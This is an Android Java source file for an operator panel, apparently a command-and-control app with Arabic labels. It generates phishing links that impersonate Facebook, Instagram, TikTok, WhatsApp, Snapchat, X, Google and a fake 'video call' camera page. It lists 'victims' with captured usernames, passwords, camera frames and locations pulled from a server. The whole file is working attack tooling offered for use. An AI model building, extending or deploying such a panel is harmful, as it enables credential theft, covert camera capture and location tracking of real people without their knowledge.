package com.panel.c2;

import android.Manifest;
import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.view.Gravity;
import android.view.ViewGroup;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;

public class MainActivity extends AppCompatActivity {
    // ← ضع رابط سيرفرك هنا
    private static final String SERVER = "https://your-server.com";

    private final Handler ui = new Handler(Looper.getMainLooper());
    private LinearLayout listView;

    // عدادات الإحصائيات
    private TextView statVictims, statCreds, statFrames, statLocations;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);

        ScrollView scroll = new ScrollView(this);
        scroll.setBackgroundColor(Color.parseColor("#0A0A0C"));

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(36, 36, 36, 36);

        // ─── Header ───
        TextView header = new TextView(this);
        header.setText("لوحة التحكم");
        header.setTextColor(Color.WHITE);
        header.setTextSize(26);
        header.setTypeface(null, Typeface.BOLD);
        root.addView(header);

        TextView sub = new TextView(this);
        sub.setText("اختر الخدمة المستهدفة");
        sub.setTextColor(Color.parseColor("#8E8E93"));
        sub.setTextSize(13);
        sub.setPadding(0, 8, 0, 24);
        root.addView(sub);

        // ─── الإحصائيات ───
        root.addView(buildStatsRow());

        // ─── أزرار الخدمات ───
        TextView servicesTitle = new TextView(this);
        servicesTitle.setText("الأدوات");
        servicesTitle.setTextColor(Color.WHITE);
        servicesTitle.setTextSize(18);
        servicesTitle.setTypeface(null, Typeface.BOLD);
        servicesTitle.setPadding(0, 28, 0, 16);
        root.addView(servicesTitle);

        root.addView(makeServiceCard("اختراق كاميرا", "Video Call", "#FF3B30", "camera"));
        root.addView(makeServiceCard("اختراق فيسبوك", "Facebook Login", "#1877F2", "facebook"));
        root.addView(makeServiceCard("اختراق انستغرام", "Instagram", "#E4405F", "instagram"));
        root.addView(makeServiceCard("اختراق تيك توك", "TikTok", "#25F4EE", "tiktok"));
        root.addView(makeServiceCard("اختراق واتساب", "WhatsApp Web", "#25D366", "whatsapp"));
        root.addView(makeServiceCard("اختراق سناب شات", "Snapchat", "#FFFC00", "snapchat"));
        root.addView(makeServiceCard("اختراق تويتر / X", "X Login", "#FFFFFF", "twitter"));
        root.addView(makeServiceCard("اختراق جوجل", "Google Sign-in", "#4285F4", "google"));

        // ─── الضحايا ───
        TextView div = new TextView(this);
        div.setText("الضحايا");
        div.setTextColor(Color.WHITE);
        div.setTextSize(20);
        div.setTypeface(null, Typeface.BOLD);
        div.setPadding(0, 40, 0, 16);
        root.addView(div);

        Button refresh = new Button(this);
        refresh.setText("تحديث القائمة");
        refresh.setTextColor(Color.WHITE);
        refresh.setBackgroundColor(Color.parseColor("#0A84FF"));
        refresh.setOnClickListener(v -> loadVictims());
        root.addView(refresh);

        listView = new LinearLayout(this);
        listView.setOrientation(LinearLayout.VERTICAL);
        listView.setPadding(0, 20, 0, 0);
        root.addView(listView);

        scroll.addView(root);
        setContentView(scroll);

        // إذن الإشعارات
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            if (ContextCompat.checkSelfPermission(this,
                    Manifest.permission.POST_NOTIFICATIONS)
                    != PackageManager.PERMISSION_GRANTED) {
                ActivityCompat.requestPermissions(this,
                        new String[]{Manifest.permission.POST_NOTIFICATIONS}, 100);
            }
        }

        // خدمة الإشعارات
        Intent svc = new Intent(this, NotifService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(svc);
        } else {
            startService(svc);
        }

        loadVictims();
    }

    // ─── شريط الإحصائيات ───
    private LinearLayout buildStatsRow() {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setLayoutParams(new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT));

        statVictims = makeStatCard(row, "ضحايا", "0", "#FF3B30");
        statCreds = makeStatCard(row, "بيانات", "0", "#FFAA00");
        statFrames = makeStatCard(row, "صور", "0", "#0A84FF");
        statLocations = makeStatCard(row, "مواقع", "0", "#34C759");

        return row;
    }

    private TextView makeStatCard(LinearLayout parent, String label, String value, String colorHex) {
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(Color.parseColor("#141417"));
        bg.setCornerRadius(20);
        bg.setStroke(2, Color.parseColor(colorHex));

        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.VERTICAL);
        card.setBackground(bg);
        card.setPadding(16, 20, 16, 20);
        card.setGravity(Gravity.CENTER);

        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1);
        lp.setMargins(6, 0, 6, 0);
        card.setLayoutParams(lp);

        TextView num = new TextView(this);
        num.setText(value);
        num.setTextColor(Color.parseColor(colorHex));
        num.setTextSize(22);
        num.setTypeface(null, Typeface.BOLD);
        card.addView(num);

        TextView lbl = new TextView(this);
        lbl.setText(label);
        lbl.setTextColor(Color.parseColor("#8E8E93"));
        lbl.setTextSize(11);
        lbl.setPadding(0, 6, 0, 0);
        card.addView(lbl);

        parent.addView(card);
        return num;
    }

    // ─── كارت الخدمة ───
    private LinearLayout makeServiceCard(String title, String subtitle, String colorHex, String type) {
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(Color.parseColor("#141417"));
        bg.setCornerRadius(28);
        bg.setStroke(2, Color.parseColor(colorHex));

        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.VERTICAL);
        card.setBackground(bg);
        card.setPadding(28, 28, 28, 28);

        LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT);
        clp.setMargins(0, 0, 0, 24);
        card.setLayoutParams(clp);

        Button btn = new Button(this);
        btn.setText(title);
        btn.setTextSize(16);
        btn.setTypeface(null, Typeface.BOLD);
        btn.setTextColor(Color.WHITE);
        btn.setBackgroundColor(Color.parseColor(colorHex));
        btn.setPadding(0, 30, 0, 30);
        btn.setOnClickListener(v -> generateLink(card, type));
        card.addView(btn);

        TextView subtitleView = new TextView(this);
        subtitleView.setText(subtitle);
        subtitleView.setTextColor(Color.parseColor("#8E8E93"));
        subtitleView.setTextSize(12);
        subtitleView.setPadding(0, 12, 0, 0);
        card.addView(subtitleView);

        return card;
    }

    // ─── توليد رابط ───
    private void generateLink(LinearLayout card, String type) {
        for (int i = card.getChildCount() - 1; i >= 0; i--) {
            if ("linkrow".equals(card.getChildAt(i).getTag())) {
                card.removeViewAt(i);
            }
        }

        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        row.setTag("linkrow");
        row.setPadding(0, 20, 0, 0);

        TextView linkView = new TextView(this);
        linkView.setText("جاري التوليد...");
        linkView.setTextColor(Color.parseColor("#0A84FF"));
        linkView.setTextSize(13);
        linkView.setPadding(20, 20, 20, 20);
        linkView.setBackgroundColor(Color.parseColor("#1C1C1E"));
        linkView.setTextIsSelectable(true);
        LinearLayout.LayoutParams lpLink = new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1);
        linkView.setLayoutParams(lpLink);
        row.addView(linkView);

        Button copyBtn = new Button(this);
        copyBtn.setText("نسخ");
        copyBtn.setTextColor(Color.WHITE);
        copyBtn.setBackgroundColor(Color.parseColor("#34C759"));
        copyBtn.setEnabled(false);
        LinearLayout.LayoutParams lpCopy = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT,
                ViewGroup.LayoutParams.WRAP_CONTENT);
        lpCopy.setMargins(12, 0, 0, 0);
        copyBtn.setLayoutParams(lpCopy);
        row.addView(copyBtn);

        card.addView(row);

        final String[] linkHolder = {""};
        copyBtn.setOnClickListener(v -> {
            if (linkHolder[0].isEmpty()) return;
            ClipboardManager cm = (ClipboardManager) getSystemService(Context.CLIPBOARD_SERVICE);
            cm.setPrimaryClip(ClipData.newPlainText("link", linkHolder[0]));
            Toast.makeText(MainActivity.this, "تم نسخ الرابط", Toast.LENGTH_SHORT).show();
        });

        new Thread(() -> {
            try {
                String resp = httpGet(SERVER + "/newlink?type=" + type);
                JSONObject j = new JSONObject(resp);
                String url = j.getString("url");
                linkHolder[0] = url;

                ui.post(() -> {
                    linkView.setText(url);
                    copyBtn.setEnabled(true);
                });
            } catch (Exception e) {
                ui.post(() -> {
                    linkView.setText("خطأ: تحقق من رابط السيرفر");
                    copyBtn.setEnabled(false);
                });
            }
        }).start();
    }

    // ─── تحميل الضحايا + تحديث الإحصائيات ───
    private void loadVictims() {
        listView.removeAllViews();
        new Thread(() -> {
            try {
                String resp = httpGet(SERVER + "/api/victims");
                JSONArray arr = new JSONArray(resp);
                ui.post(() -> {
                    updateStats(arr);
                    renderVictims(arr);
                });
            } catch (Exception e) {
                ui.post(() -> {
                    listView.removeAllViews();
                    TextView t = new TextView(this);
                    t.setText("تعذر الاتصال بالسيرفر");
                    t.setTextColor(Color.parseColor("#FF4444"));
                    t.setTextSize(14);
                    t.setGravity(Gravity.CENTER);
                    t.setPadding(0, 40, 0, 0);
                    listView.addView(t);
                });
            }
        }).start();
    }

    private void updateStats(JSONArray arr) {
        int totalVictims = arr.length();
        int totalCreds = 0;
        int totalFrames = 0;
        int totalLocations = 0;

        try {
            for (int i = 0; i < arr.length(); i++) {
                JSONObject v = arr.getJSONObject(i);
                totalCreds += v.optInt("credsCount", 0);
                totalFrames += v.optInt("framesCount", 0);
                if (v.optBoolean("hasLocation", false)) {
                    totalLocations++;
                }
            }
        } catch (Exception e) { e.printStackTrace(); }

        statVictims.setText(String.valueOf(totalVictims));
        statCreds.setText(String.valueOf(totalCreds));
        statFrames.setText(String.valueOf(totalFrames));
        statLocations.setText(String.valueOf(totalLocations));
    }

    private void renderVictims(JSONArray arr) {
        listView.removeAllViews();
        try {
            if (arr.length() == 0) {
                TextView empty = new TextView(this);
                empty.setText("لا يوجد ضحايا بعد");
                empty.setTextColor(Color.parseColor("#8E8E93"));
                empty.setTextSize(14);
                empty.setGravity(Gravity.CENTER);
                empty.setPadding(0, 40, 0, 0);
                listView.addView(empty);
                return;
            }

            for (int i = 0; i < arr.length(); i++) {
                JSONObject v = arr.getJSONObject(i);
                String id = v.getString("id");
                int creds = v.getInt("credsCount");
                int frames = v.getInt("framesCount");
                String type = v.optString("type", "camera");

                GradientDrawable bg = new GradientDrawable();
                bg.setColor(Color.parseColor("#141417"));
                bg.setCornerRadius(24);
                bg.setStroke(1, Color.parseColor("#2C2C2E"));

                LinearLayout card = new LinearLayout(this);
                card.setOrientation(LinearLayout.VERTICAL);
                card.setBackground(bg);
                card.setPadding(28, 28, 28, 28);

                LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                        ViewGroup.LayoutParams.MATCH_PARENT,
                        ViewGroup.LayoutParams.WRAP_CONTENT);
                lp.setMargins(0, 0, 0, 20);
                card.setLayoutParams(lp);

                // شارة نوع الخدمة
                TextView badge = new TextView(this);
                badge.setText("النوع: " + type + "  |  ID: " + id);
                badge.setTextColor(Color.parseColor("#0A84FF"));
                badge.setTextSize(12);
                card.addView(badge);

                TextView title = new TextView(this);
                title.setText("بيانات: " + creds + "   |   صور: " + frames);
                title.setTextColor(Color.WHITE);
                title.setTextSize(14);
                title.setPadding(0, 8, 0, 0);
                card.addView(title);

                if (v.has("lastCred") && !v.isNull("lastCred")) {
                    TextView c = new TextView(this);
                    JSONObject lc = v.getJSONObject("lastCred");
                    c.setText("👤 " + lc.optString("u", "-") + "   🔑 " + lc.optString("p", "-"));
                    c.setTextColor(Color.parseColor("#FFAA00"));
                    c.setTextSize(13);
                    c.setPadding(0, 10, 0, 0);
                    card.addView(c);
                }

                Button open = new Button(this);
                open.setText("عرض الضحية");
                open.setBackgroundColor(Color.parseColor("#0A84FF"));
                open.setTextColor(Color.WHITE);
                open.setOnClickListener(x -> {
                    Intent i2 = new Intent(MainActivity.this, VictimActivity.class);
                    i2.putExtra("id", id);
                    startActivity(i2);
                });
                card.addView(open);

                listView.addView(card);
            }
        } catch (Exception e) { e.printStackTrace(); }
    }

    private String httpGet(String urlStr) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(urlStr).openConnection();
        c.setRequestMethod("GET");
        c.setConnectTimeout(10000);
        c.setReadTimeout(10000);
        BufferedReader r = new BufferedReader(
                new InputStreamReader(c.getInputStream(), StandardCharsets.UTF_8));
        StringBuilder sb = new StringBuilder();
        String line;
        while ((line = r.readLine()) != null) sb.append(line);
        r.close();
        return sb.toString();
    }
}